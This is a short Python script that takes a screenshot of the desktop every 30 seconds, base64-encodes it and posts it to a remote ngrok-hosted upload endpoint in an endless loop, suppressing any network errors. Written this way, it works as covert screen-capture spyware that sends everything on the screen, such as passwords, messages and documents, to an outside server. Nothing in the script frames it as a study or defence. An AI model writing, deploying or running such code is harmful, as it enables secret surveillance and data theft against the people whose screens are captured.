import requests
import base64
import pyautogui
import io
import time

# URL to send screenshots to
server_url = "https://nonmetamorphous-ungentlemanlike-guillermina.ngrok-free.dev/upload_screenshot"

while True:
    # Take a screenshot
    screenshot = pyautogui.screenshot()

    # Save the screenshot to bytes
    buffered = io.BytesIO()
    screenshot.save(buffered, format="PNG")
    image_b64 = base64.b64encode(buffered.getvalue()).decode('utf-8')

    # Send to server
    try:
        response = requests.post(server_url, json={"screenshot": image_b64})
        print(response.json())
    except requests.exceptions.RequestException as e:
        pass

    # Wait 30 seconds before next screenshot
    time.sleep(30)
